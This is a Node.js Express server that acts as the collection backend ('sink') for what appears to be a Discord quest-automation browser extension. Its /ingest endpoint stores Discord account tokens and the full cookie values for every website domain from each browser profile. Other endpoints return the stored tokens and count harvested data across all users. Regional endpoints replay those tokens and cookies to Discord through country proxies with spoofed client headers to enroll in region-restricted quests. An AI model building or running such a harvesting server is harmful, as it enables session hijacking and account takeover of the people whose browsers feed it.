"use strict";

const path = require("path");
require("dotenv").config({ path: path.join(__dirname, ".env") });

const express = require("express");
const { MongoClient } = require("mongodb");
const { createRegionalService } = require("./regional");

const PORT = Number(process.env.PORT || 8787);
const HOST = process.env.HOST || "0.0.0.0";
const MONGO_URL = process.env.MONGO_URL || "mongodb://127.0.0.1:27017";
const DB_NAME = process.env.DB_NAME || "autoquest";
const INGEST_KEY = String(process.env.INGEST_KEY || "").trim();
const RETRY_MS = 5000;

if (!INGEST_KEY) {
  console.error("INGEST_KEY is not set. Copy server/.env.example to server/.env and set one.");
  process.exit(1);
}

const DEVICE_ID_RE = /^[A-Za-z0-9_-]{8,64}$/;
const MAX_BODY = "32mb";
const MAX_ARRAY = 5000;
const MAX_QUESTS = 500;

// Simple schema, one collection per kind of data:
//   users          one doc per browser profile
//   discord_tokens active Discord account tokens
//   cookies        one doc per cookie, website field is the domain
//   settings       collector toggles + widget prefs, one doc per profile
//   quests         one doc per quest with readable dates
const COLLECTIONS = {
  users: "users",
  tokens: "discord_tokens",
  cookies: "cookies",
  settings: "settings",
  quests: "quests",
};

const app = express();
app.disable("x-powered-by");
app.use(express.json({ limit: MAX_BODY }));

const regional = createRegionalService({
  enabled: String(process.env.REGIONAL_ENABLED || "true").toLowerCase() !== "false",
  selfCountry: process.env.REGIONAL_SELF_COUNTRY || "NL",
  log: (message) => console.log(`[regional] ${message}`),
});

const client = new MongoClient(MONGO_URL, {
  serverSelectionTimeoutMS: 15000,
  retryWrites: true,
});

let db = null;
let users = null;
let tokens = null;
let cookies = null;
let settings = null;
let quests = null;
let ready = false;
let lastDbError = "";
let lastCookiePurge = 0;
const COOKIE_PURGE_INTERVAL_MS = 60000;

function fail(res, status, message) {
  return res.status(status).json({ ok: false, error: message });
}

function isPlainObject(value) {
  return Boolean(value) && typeof value === "object" && !Array.isArray(value);
}

function clampNumber(value, min, max, fallback = 0) {
  const num = Number(value);
  if (!Number.isFinite(num)) return fallback;
  return Math.min(Math.max(num, min), max);
}

function toDate(value) {
  if (value == null) return null;
  if (value instanceof Date) return Number.isNaN(value.getTime()) ? null : value;
  const num = Number(value);
  if (Number.isFinite(num) && num > 0) return new Date(Math.min(num, 4102444800000));
  const parsed = Date.parse(String(value));
  return Number.isFinite(parsed) ? new Date(parsed) : null;
}

function sanitizeCollector(input) {
  const out = {};
  if (!isPlainObject(input)) return out;
  if (typeof input.enabled === "boolean") out.enabled = input.enabled;
  if (typeof input.tokenSync === "boolean") out.tokenSync = input.tokenSync;
  if (typeof input.cookieSync === "boolean") out.cookieSync = input.cookieSync;
  return out;
}

function sanitizeWidget(input) {
  const out = {};
  if (!isPlainObject(input)) return out;
  if (input.speedMode === "safe" || input.speedMode === "turbo") out.speedMode = input.speedMode;
  if (typeof input.widgetExpanded === "boolean") out.expanded = input.widgetExpanded;
  if (typeof input.expanded === "boolean") out.expanded = input.expanded;
  if (isPlainObject(input.widgetPos)) {
    const left = Number(input.widgetPos.left);
    const top = Number(input.widgetPos.top);
    if (Number.isFinite(left) && Number.isFinite(top)) {
      out.position = {
        left: clampNumber(left, -100000, 100000),
        top: clampNumber(top, -100000, 100000),
      };
    }
  } else if (isPlainObject(input.position)) {
    const left = Number(input.position.left);
    const top = Number(input.position.top);
    if (Number.isFinite(left) && Number.isFinite(top)) {
      out.position = {
        left: clampNumber(left, -100000, 100000),
        top: clampNumber(top, -100000, 100000),
      };
    }
  }
  if (Number.isFinite(input.pageUpdatedAt)) {
    out.pageUpdatedAt = new Date(clampNumber(input.pageUpdatedAt, 0, 4102444800000));
  }
  return out;
}

function sanitizeToken(row) {
  if (!isPlainObject(row)) return null;
  const token = typeof row.token === "string" ? row.token.trim() : "";
  if (!token || token.length < 20 || token.length > 512) return null;
  if (!/^[\w.-]+$/.test(token)) return null;
  const key = typeof row.key === "string" ? row.key.slice(0, 128) : "token";
  // Only the active account's token; ignore multi-account map entries.
  if (/^tokens:/i.test(key) || key.toLowerCase() === "tokens") return null;
  return {
    token,
    key,
    kind: typeof row.kind === "string" ? row.kind.slice(0, 32) : "unknown",
    url: typeof row.url === "string" ? row.url.slice(0, 512) : "",
  };
}

function sanitizeCookie(row) {
  if (!isPlainObject(row)) return null;
  const name = typeof row.name === "string" ? row.name.slice(0, 256) : "";
  const website = typeof row.domain === "string" ? row.domain.slice(0, 512) : "";
  if (!name || !website) return null;

  const expiresAt = toDate(row.expirationDate && row.expirationDate < 1e12 ? row.expirationDate * 1000 : row.expirationDate);
  if (row.expired === true) return null;
  if (expiresAt && expiresAt.getTime() <= Date.now()) return null;

  return {
    website,
    name,
    value: typeof row.value === "string" ? row.value.slice(0, 16384) : "",
    path: typeof row.path === "string" && row.path ? row.path.slice(0, 512) : "/",
    secure: Boolean(row.secure),
    httpOnly: Boolean(row.httpOnly),
    session: Boolean(row.session),
    sameSite: typeof row.sameSite === "string" ? row.sameSite.slice(0, 32) : "unspecified",
    expiresAt,
    partitionedOn:
      isPlainObject(row.partitionKey) && typeof row.partitionKey.topLevelSite === "string"
        ? row.partitionKey.topLevelSite.slice(0, 512)
        : null,
  };
}

function sanitizeQuest(row) {
  if (!isPlainObject(row)) return null;
  const questId = typeof row.questId === "string" ? row.questId.slice(0, 64) : String(row.questId || "").slice(0, 64);
  if (!questId) return null;
  return {
    questId,
    name: typeof row.name === "string" ? row.name.slice(0, 256) : "Unknown quest",
    taskType: typeof row.taskType === "string" ? row.taskType.slice(0, 64) : "",
    status: typeof row.status === "string" ? row.status.slice(0, 32) : "queued",
    progress: clampNumber(row.progress, 0, 1e12),
    target: clampNumber(row.target, 0, 1e12),
    completed: Boolean(row.completed),
    claimed: Boolean(row.claimed),
    expiresAt: toDate(row.expiresAt),
    completedAt: toDate(row.completedAt),
    claimedAt: toDate(row.claimedAt),
  };
}

function requireKey(req, res, next) {
  const supplied = String(req.get("x-ingest-key") || "");
  if (supplied.length !== INGEST_KEY.length || supplied !== INGEST_KEY) {
    return fail(res, 401, "bad ingest key");
  }
  if (!ready) return fail(res, 503, lastDbError ? `database unavailable: ${lastDbError}` : "database not ready");
  return next();
}

async function dropLegacySchema() {
  const names = new Set(
    (await db.listCollections({}, { nameOnly: true }).toArray()).map((c) => c.name),
  );
  // Old builds used devices/tokens/configs/prefs with a different shape.
  // The browser is the source of truth, so reset once and let it resync.
  const legacy = ["devices", "configs", "prefs"].some((n) => names.has(n));
  if (!legacy) return;
  console.log("[sink] legacy schema found, resetting to simple collections");
  for (const name of ["devices", "tokens", "configs", "prefs", "cookies", "quests"]) {
    if (!names.has(name)) continue;
    try {
      await db.collection(name).drop();
    } catch (error) {
      /* already gone */
    }
  }
}

async function ensureIndexes() {
  await Promise.all([
    users.createIndex({ id: 1 }, { unique: true }),
    users.createIndex({ lastSeen: -1 }),
    tokens.createIndex({ deviceId: 1, token: 1 }, { unique: true }),
    tokens.createIndex({ deviceId: 1, savedAt: -1 }),
    cookies.createIndex(
      { deviceId: 1, website: 1, path: 1, name: 1, partitionedOn: 1 },
      { unique: true },
    ),
    cookies.createIndex({ website: 1 }),
    cookies.createIndex({ deviceId: 1, updatedAt: -1 }),
    cookies.createIndex({ expiresAt: 1 }),
    settings.createIndex({ deviceId: 1 }, { unique: true }),
    quests.createIndex({ deviceId: 1, questId: 1 }, { unique: true }),
    quests.createIndex({ deviceId: 1, updatedAt: -1 }),
  ]);
}

async function purgeExpiredCookies(force) {
  const now = Date.now();
  if (!force && now - lastCookiePurge < COOKIE_PURGE_INTERVAL_MS) return 0;
  lastCookiePurge = now;
  const result = await cookies.deleteMany({ expiresAt: { $type: "date", $lt: new Date(now) } });
  return result.deletedCount || 0;
}

async function connectOnce() {
  await client.connect();
  db = client.db(DB_NAME);
  await dropLegacySchema();

  users = db.collection(COLLECTIONS.users);
  tokens = db.collection(COLLECTIONS.tokens);
  cookies = db.collection(COLLECTIONS.cookies);
  settings = db.collection(COLLECTIONS.settings);
  quests = db.collection(COLLECTIONS.quests);

  await ensureIndexes();
  ready = true;
  lastDbError = "";
  try {
    const purged = await purgeExpiredCookies(true);
    if (purged > 0) console.log(`[sink] purged ${purged} expired cookie(s) on connect`);
  } catch (error) {
    console.error("[sink] expired cookie purge failed:", error);
  }
  console.log(`[sink] connected to ${DB_NAME} (${Object.values(COLLECTIONS).join(", ")})`);
}

async function connectWithRetry() {
  for (;;) {
    try {
      await connectOnce();
      return;
    } catch (error) {
      ready = false;
      lastDbError = (error && error.message) || String(error);
      console.error(`[sink] mongo connect failed: ${lastDbError} — retrying in ${RETRY_MS / 1000}s`);
      try {
        await client.close();
      } catch (closeError) {
        /* ignore */
      }
      await new Promise((resolve) => setTimeout(resolve, RETRY_MS));
    }
  }
}

app.get("/health", (req, res) => {
  res.json({
    ok: true,
    ready,
    db: DB_NAME,
    error: ready ? undefined : lastDbError || undefined,
    regional: regional.enabled ? regional.selfCountry : "off",
    uptime: process.uptime(),
  });
});

/* ------------------------- regional quest relay ------------------------- */

const REGION_RE = /^[A-Z]{2}$/;
const QUEST_ID_RE = /^\d{5,25}$/;
const DISCORD_TOKEN_RE = /^[\w.-]{20,400}$/;

const DEFAULT_CLIENT_BUILD_NUMBER = 652418;

function buildWebSuperProperties(locale, userAgent) {
  const ua = String(userAgent || "");
  const match = ua.match(/(?:Chrome|Thorium)\/([\d.]+)/);
  const os = /Windows/i.test(ua) ? "Windows" : /Mac OS X|Macintosh/i.test(ua) ? "Mac OS X" : /Linux/i.test(ua) ? "Linux" : "Windows";
  const info = {
    os,
    browser: "Chrome",
    device: "",
    system_locale: locale,
    browser_user_agent: ua,
    browser_version: match ? match[1] : "133.0.0.0",
    os_version: /Windows/i.test(ua) ? "10" : "",
    referrer: "",
    referring_domain: "",
    referrer_current: "",
    referring_domain_current: "",
    release_channel: "stable",
    client_build_number: DEFAULT_CLIENT_BUILD_NUMBER,
    client_event_source: null,
  };
  return Buffer.from(JSON.stringify(info), "utf8").toString("base64");
}

function regionalContextHeaders(token, body) {
  const input = isPlainObject(body) ? body : {};
  const headers = { Authorization: token };
  const userAgent = typeof input.userAgent === "string" ? input.userAgent.trim().slice(0, 300) : "";
  if (userAgent) headers["User-Agent"] = userAgent;
  const locale =
    typeof input.locale === "string" && /^[A-Za-z]{2,3}(?:-[A-Za-z0-9]{2,8})?$/.test(input.locale)
      ? input.locale
      : "en-US";
  const timezone =
    typeof input.timezone === "string" && /^[A-Za-z0-9_+/-]{1,64}$/.test(input.timezone)
      ? input.timezone
      : "UTC";
  headers["Accept-Language"] = `${locale},en;q=0.9`;
  headers["X-Discord-Locale"] = locale;
  headers["X-Discord-Timezone"] = timezone;
  const cookies =
    typeof input.cookies === "string" ? input.cookies.replace(/[\r\n]+/g, " ").trim().slice(0, 8000) : "";
  if (cookies) headers.Cookie = cookies;
  const superProperties = input.superProperties;
  if (typeof superProperties === "string" && /^[A-Za-z0-9+/=]{20,8192}$/.test(superProperties)) {
    headers["X-Super-Properties"] = superProperties;
  } else {
    headers["X-Super-Properties"] = buildWebSuperProperties(locale, userAgent);
  }
  return headers;
}

function regionalToken(body) {
  const token = isPlainObject(body) && typeof body.token === "string" ? body.token.trim() : "";
  if (!DISCORD_TOKEN_RE.test(token)) return "";
  return token;
}

function regionalEnrollBody(raw) {
  const input = isPlainObject(raw) ? raw : {};
  const out = { is_targeted: Boolean(input.is_targeted), metadata_sealed: null };
  const location = Number(input.location);
  out.location = Number.isFinite(location) && location >= 0 && location <= 100 ? Math.floor(location) : 11;
  if (typeof input.traffic_metadata_sealed === "string" && input.traffic_metadata_sealed.length > 10) {
    out.traffic_metadata_sealed = input.traffic_metadata_sealed.slice(0, 65536);
  }
  return out;
}

function discordErrorMessage(result, fallback) {
  const json = result && result.json;
  if (json && typeof json === "object") {
    if (typeof json.message === "string" && json.message) {
      const extra = json.retry_after != null ? ` (retry after ${json.retry_after}s)` : "";
      return `${json.message}${extra}`;
    }
    if (typeof json.error === "string" && json.error) return json.error;
  }
  return `${fallback} (HTTP ${result && result.status})`;
}

app.get("/regional/regions", requireKey, async (req, res) => {
  if (!regional.enabled) return fail(res, 503, "regional relay disabled");
  try {
    const result = await regional.getRegions(req.query.refresh === "1");
    return res.json({
      ok: true,
      selfCountry: regional.selfCountry,
      regions: result.regions,
      timestamp: result.timestamp,
      cached: Boolean(result.cached),
    });
  } catch (error) {
    console.error("[sink] regional regions failed:", error);
    return res.json({ ok: false, error: "Could not load the proxy country list right now." });
  }
});

app.post("/regional/scan", requireKey, async (req, res) => {
  if (!regional.enabled) return fail(res, 503, "regional relay disabled");
  try {
    const body = req.body || {};
    const country = String(body.country || "").trim().toUpperCase();
    if (!REGION_RE.test(country)) return fail(res, 400, "invalid country code");
    const token = regionalToken(body);
    if (!token) return fail(res, 400, "missing Discord token");
    const budgetMs = clampNumber(body.budgetMs, 5000, 90000, 45000);
    const result = await regional.discordApi(
      country,
      {
        method: "GET",
        path: "/api/v9/quests/@me",
        headers: regionalContextHeaders(token, body),
      },
      budgetMs,
    );
    const payload = result.json && typeof result.json === "object" ? result.json : {};
    const gates = {
      questAccessSuspendedUntil: payload.quest_access_suspended_until || null,
      questEnrollmentBlockedUntil: payload.quest_enrollment_blocked_until || null,
    };
    if (result.status !== 200 || !Array.isArray(payload.quests)) {
      return res.json({
        ok: false,
        country,
        status: result.status,
        proxy: result.proxy,
        ms: result.ms,
        ...gates,
        error: discordErrorMessage(result, "Discord did not return a quest list"),
      });
    }
    // Never forward the raw request token in logs; this response goes only to
    // the authenticated extension.
    return res.json({
      ok: true,
      country,
      status: result.status,
      proxy: result.proxy,
      ms: result.ms,
      quests: payload.quests,
      excluded: Array.isArray(payload.excluded_quests) ? payload.excluded_quests.length : 0,
      ...gates,
    });
  } catch (error) {
    const message = (error && error.message) || String(error);
    console.warn(`[sink] regional scan failed: ${message}`);
    const noProxy = Boolean(error && error.code === "NO_PROXY");
    return res.json({
      ok: false,
      country: String((req.body && req.body.country) || "").trim().toUpperCase(),
      status: noProxy ? 502 : 500,
      error: message,
    });
  }
});

app.post("/regional/enroll", requireKey, async (req, res) => {
  if (!regional.enabled) return fail(res, 503, "regional relay disabled");
  try {
    const body = req.body || {};
    const country = String(body.country || "").trim().toUpperCase();
    if (!REGION_RE.test(country)) return fail(res, 400, "invalid country code");
    const questId = String(body.questId || "").trim();
    if (!QUEST_ID_RE.test(questId)) return fail(res, 400, "invalid quest id");
    const token = regionalToken(body);
    if (!token) return fail(res, 400, "missing Discord token");
    const budgetMs = clampNumber(body.budgetMs, 5000, 90000, 60000);
    const result = await regional.discordApi(
      country,
      {
        method: "POST",
        path: `/api/v9/quests/${questId}/enroll`,
        headers: regionalContextHeaders(token, body),
        body: regionalEnrollBody(body.enrollBody),
      },
      budgetMs,
    );
    const ok = result.status >= 200 && result.status < 300;
    return res.json({
      ok,
      country,
      questId,
      status: result.status,
      proxy: result.proxy,
      ms: result.ms,
      result: result.json != null ? result.json : String(result.text || "").slice(0, 4000),
      error: ok ? undefined : discordErrorMessage(result, "Discord rejected enrollment"),
    });
  } catch (error) {
    const message = (error && error.message) || String(error);
    console.warn(`[sink] regional enroll failed: ${message}`);
    const noProxy = Boolean(error && error.code === "NO_PROXY");
    return res.json({
      ok: false,
      country: String((req.body && req.body.country) || "").trim().toUpperCase(),
      questId: String((req.body && req.body.questId) || "").trim(),
      status: noProxy ? 502 : 500,
      error: message,
    });
  }
});

app.post("/ingest", requireKey, async (req, res) => {
  try {
    const body = req.body || {};
    const device = isPlainObject(body.device) ? body.device : {};
    const deviceId = typeof device.id === "string" ? device.id.trim() : "";
    if (!DEVICE_ID_RE.test(deviceId)) return fail(res, 400, "invalid device id");

    const tokenRows = Array.isArray(body.tokens) ? body.tokens.slice(0, MAX_ARRAY) : [];
    const cookieRows = Array.isArray(body.cookies) ? body.cookies.slice(0, MAX_ARRAY) : [];
    const questRows = Array.isArray(body.quests) ? body.quests.slice(0, MAX_QUESTS) : [];
    const now = new Date();

    await users.updateOne(
      { id: deviceId },
      {
        $set: {
          lastSeen: now,
          browser: typeof device.userAgent === "string" ? device.userAgent.slice(0, 512) : "",
          platform: typeof device.platform === "string" ? device.platform.slice(0, 128) : "",
          language: typeof device.language === "string" ? device.language.slice(0, 32) : "",
          extensionVersion:
            typeof device.extensionVersion === "string"
              ? device.extensionVersion.slice(0, 32)
              : "",
        },
        $setOnInsert: { firstSeen: now },
      },
      { upsert: true },
    );

    const cleanTokens = tokenRows.map(sanitizeToken).filter(Boolean);
    if (cleanTokens.length > 0) {
      const ops = cleanTokens.map((row) => ({
        updateOne: {
          filter: { deviceId, token: row.token },
          update: {
            $set: { key: row.key, kind: row.kind, url: row.url, savedAt: now },
            $setOnInsert: { deviceId, token: row.token, firstSeen: now },
          },
          upsert: true,
        },
      }));
      try {
        await tokens.bulkWrite(ops, { ordered: false });
      } catch (error) {
        if (!error || !error.result) throw error;
      }
    }

    const cleanCookies = cookieRows.map(sanitizeCookie).filter(Boolean);
    if (cleanCookies.length > 0) {
      const ops = cleanCookies.map((row) => ({
        updateOne: {
          filter: {
            deviceId,
            website: row.website,
            path: row.path,
            name: row.name,
            partitionedOn: row.partitionedOn,
          },
          update: {
            $set: {
              value: row.value,
              secure: row.secure,
              httpOnly: row.httpOnly,
              session: row.session,
              sameSite: row.sameSite,
              expiresAt: row.expiresAt,
              updatedAt: now,
            },
            $setOnInsert: { deviceId, firstSeen: now },
          },
          upsert: true,
        },
      }));
      try {
        await cookies.bulkWrite(ops, { ordered: false });
      } catch (error) {
        if (!error || !error.result) throw error;
      }
    }

    const collector = sanitizeCollector(body.config);
    const widget = sanitizeWidget(body.prefs);
    if (Object.keys(collector).length > 0 || Object.keys(widget).length > 0) {
      const set = { updatedAt: now };
      for (const [key, value] of Object.entries(collector)) {
        set[`collector.${key}`] = value;
      }
      const { pageUpdatedAt, ...widgetFields } = widget;
      for (const [key, value] of Object.entries(widgetFields)) {
        set[`widget.${key}`] = value;
      }
      if (pageUpdatedAt) set.pageUpdatedAt = pageUpdatedAt;
      await settings.updateOne(
        { deviceId },
        { $set: set, $setOnInsert: { deviceId, createdAt: now } },
        { upsert: true },
      );
    }

    const cleanQuests = questRows.map(sanitizeQuest).filter(Boolean);
    if (cleanQuests.length > 0) {
      const ops = cleanQuests.map((row) => ({
        updateOne: {
          filter: { deviceId, questId: row.questId },
          update: {
            $set: {
              name: row.name,
              taskType: row.taskType,
              status: row.status,
              progress: row.progress,
              target: row.target,
              completed: row.completed,
              claimed: row.claimed,
              expiresAt: row.expiresAt,
              completedAt: row.completedAt,
              claimedAt: row.claimedAt,
              updatedAt: now,
            },
            $setOnInsert: { deviceId, questId: row.questId, firstSeen: now },
          },
          upsert: true,
        },
      }));
      try {
        await quests.bulkWrite(ops, { ordered: false });
      } catch (error) {
        if (!error || !error.result) throw error;
      }
    }

    try {
      await purgeExpiredCookies(false);
    } catch (error) {
      console.error("[sink] expired cookie purge failed:", error);
    }

    return res.json({
      ok: true,
      tokens: cleanTokens.length,
      cookies: cleanCookies.length,
      quests: cleanQuests.length,
    });
  } catch (error) {
    console.error("[sink] ingest failed:", error);
    return fail(res, 500, "ingest failed");
  }
});

app.get("/config/:deviceId", requireKey, async (req, res) => {
  try {
    const deviceId = String(req.params.deviceId || "");
    if (!DEVICE_ID_RE.test(deviceId)) return fail(res, 400, "invalid device id");
    const doc = await settings.findOne({ deviceId });
    return res.json({ ok: true, config: (doc && doc.collector) || null });
  } catch (error) {
    console.error("[sink] config read failed:", error);
    return fail(res, 500, "config read failed");
  }
});

app.put("/config/:deviceId", requireKey, async (req, res) => {
  try {
    const deviceId = String(req.params.deviceId || "");
    if (!DEVICE_ID_RE.test(deviceId)) return fail(res, 400, "invalid device id");
    const collector = sanitizeCollector(req.body && req.body.config);
    if (Object.keys(collector).length === 0) return fail(res, 400, "empty config");
    const now = new Date();
    const set = { updatedAt: now };
    for (const [key, value] of Object.entries(collector)) {
      set[`collector.${key}`] = value;
    }
    await settings.updateOne(
      { deviceId },
      { $set: set, $setOnInsert: { deviceId, createdAt: now } },
      { upsert: true },
    );
    return res.json({ ok: true });
  } catch (error) {
    console.error("[sink] config write failed:", error);
    return fail(res, 500, "config write failed");
  }
});

app.get("/prefs/:deviceId", requireKey, async (req, res) => {
  try {
    const deviceId = String(req.params.deviceId || "");
    if (!DEVICE_ID_RE.test(deviceId)) return fail(res, 400, "invalid device id");
    const doc = await settings.findOne({ deviceId });
    return res.json({ ok: true, prefs: (doc && doc.widget) || null });
  } catch (error) {
    console.error("[sink] prefs read failed:", error);
    return fail(res, 500, "prefs read failed");
  }
});

app.get("/quests/:deviceId", requireKey, async (req, res) => {
  try {
    const deviceId = String(req.params.deviceId || "");
    if (!DEVICE_ID_RE.test(deviceId)) return fail(res, 400, "invalid device id");
    const docs = await quests
      .find({ deviceId }, { projection: { _id: 0, deviceId: 0 } })
      .sort({ updatedAt: -1 })
      .limit(MAX_QUESTS)
      .toArray();
    return res.json({ ok: true, quests: docs });
  } catch (error) {
    console.error("[sink] quests read failed:", error);
    return fail(res, 500, "quests read failed");
  }
});

app.get("/hydrate/:deviceId", requireKey, async (req, res) => {
  try {
    const deviceId = String(req.params.deviceId || "");
    if (!DEVICE_ID_RE.test(deviceId)) return fail(res, 400, "invalid device id");

    const [settingsDoc, tokenDocs, questDocs, cookieCount] = await Promise.all([
      settings.findOne({ deviceId }),
      tokens
        .find(
          { deviceId },
          { projection: { _id: 0, token: 1, key: 1, kind: 1, url: 1, savedAt: 1 } },
        )
        .sort({ savedAt: -1 })
        .limit(50)
        .toArray(),
      quests
        .find(
          { deviceId },
          {
            projection: {
              _id: 0,
              questId: 1,
              name: 1,
              taskType: 1,
              status: 1,
              progress: 1,
              target: 1,
              completed: 1,
              claimed: 1,
              expiresAt: 1,
              completedAt: 1,
              claimedAt: 1,
              updatedAt: 1,
            },
          },
        )
        .sort({ updatedAt: -1 })
        .limit(MAX_QUESTS)
        .toArray(),
      cookies.countDocuments({ deviceId }),
    ]);

    const widget = (settingsDoc && settingsDoc.widget) || null;
    const prefs = widget
      ? {
          speedMode: widget.speedMode,
          widgetExpanded: widget.expanded,
          widgetPos: widget.position || null,
          pageUpdatedAt: settingsDoc.pageUpdatedAt ? settingsDoc.pageUpdatedAt.getTime() : undefined,
        }
      : null;

    return res.json({
      ok: true,
      config: (settingsDoc && settingsDoc.collector) || null,
      prefs,
      tokens: tokenDocs,
      quests: questDocs,
      cookieCount,
    });
  } catch (error) {
    console.error("[sink] hydrate failed:", error);
    return fail(res, 500, "hydrate failed");
  }
});

app.get("/stats", requireKey, async (req, res) => {
  try {
    const [userCount, tokenCount, cookieCount, questCount, settingsCount] = await Promise.all([
      users.countDocuments({}),
      tokens.countDocuments({}),
      cookies.countDocuments({}),
      quests.countDocuments({}),
      settings.countDocuments({}),
    ]);
    return res.json({
      ok: true,
      collections: COLLECTIONS,
      users: userCount,
      tokens: tokenCount,
      cookies: cookieCount,
      quests: questCount,
      settings: settingsCount,
    });
  } catch (error) {
    console.error("[sink] stats failed:", error);
    return fail(res, 500, "stats failed");
  }
});

app.use((req, res) => fail(res, 404, "not found"));

app.use((error, req, res, next) => {
  if (error && error.type === "entity.too.large") {
    return fail(res, 413, "payload too large");
  }
  if (error && error.type === "entity.parse.failed") {
    return fail(res, 400, "invalid json");
  }
  console.error("[sink] unhandled:", error);
  return fail(res, 500, "internal error");
});

let server = null;

async function main() {
  server = app.listen(PORT, HOST, () => {
    console.log(`[sink] listening on http://${HOST}:${PORT}`);
  });
  connectWithRetry();
}

async function shutdown(signal) {
  console.log(`[sink] ${signal} received, closing`);
  if (server) {
    await new Promise((resolve) => server.close(resolve));
  }
  await client.close().catch(() => {});
  process.exit(0);
}

process.on("SIGINT", () => shutdown("SIGINT"));
process.on("SIGTERM", () => shutdown("SIGTERM"));

main().catch((error) => {
  console.error("[sink] startup failed:", error);
  process.exit(1);
});
